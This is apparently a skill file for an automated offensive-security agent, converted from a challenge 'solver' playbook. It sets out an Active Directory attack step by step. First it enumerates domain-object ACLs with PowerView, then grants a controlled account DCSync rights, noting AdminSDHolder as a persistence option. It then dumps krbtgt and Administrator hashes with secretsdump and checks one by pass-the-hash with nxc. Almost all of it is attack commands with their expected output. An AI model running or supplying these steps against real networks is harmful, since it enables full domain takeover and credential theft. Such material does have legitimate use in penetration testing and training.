---
id: ad-acl-abuse-grant-dcsync-rights-and-dump-domain-secrets
name: AD ACL abuse - grant DCSync rights and dump domain secrets
description: Enumerate ACLs that grant GenericAll or replication rights over the domain object, add DCSync rights to a controlled principal, and replicate credentials without an interactive logon.
category: misc
triggers: [writedacl or genericall on domain object, adminsdholder acl abuse, bloodhound shows dcsync path, writedacl to dcsync, genericall domain object, adminsdholder acl, acl abuse, dcsync, acl, abuse]
tools: [nxc]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 50
network: true
validation: imported
source_playbook: ad-acl-dcsync-solver
source_type: technique
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [PowerView, Add-ObjectACL, impacket secretsdump, Mimikatz]
---
# AD ACL abuse - grant DCSync rights and dump domain secrets

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `ad-acl-dcsync-solver.json` (`TECH-D0B6A9342DB245EF`)
**Source validation:** `imported`

## When to use

- WriteDACL or GenericAll on domain object
- AdminSDHolder ACL abuse
- BloodHound shows DCSync path

**Not for:**
- Requires an ACL primitive; without it use Kerberoasting or ADCS

## Steps

### 1. Enumerate ACLs granting replication or GenericAll

Inspect the domain object ACL for replication GUIDs or GenericAll held by a controlled principal.

```bash
Get-ObjectACL "DC=<DOMAIN>,DC=local" -ResolveGUIDs | ? { ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ObjectAceType -match 'Replication-Get') }
```

**Expected:** ACE rows with IdentityReference and replication/GenericAll rights

### 2. Resolve the SID to a controlled principal

Map the SID from the ACE to a username or group you control.

```bash
Get-ADUser -Identity <SID>; wmic useraccount get name,sid
```

**Expected:** Principal name matching the controlled account

### 3. Grant DCSync replication rights

Add DCSync rights to the controlled principal on the domain object. AdminSDHolder is an alternative persistence location that propagates on the next cycle.

```bash
Add-ObjectACL -TargetDistinguishedName "DC=<DOMAIN>,DC=local" -PrincipalSamAccountName '<USER>' -Rights DCSync
```

**Expected:** ACE added successfully

### 4. Replicate domain secrets

Use the new rights to request replication data for privileged accounts.

```bash
secretsdump.py <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

**Expected:** krbtgt and Administrator hashes returned

### 5. Validate a recovered hash

Confirm the dumped hash authenticates before using it further.

```bash
nxc smb <DC_IP> -u Administrator -H <NT_HASH> -d <DOMAIN>
```

**Expected:** STATUS_SUCCESS

## Placeholders to review

`SID`, `PASSWORD`, `DC_IP`, `NT_HASH`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
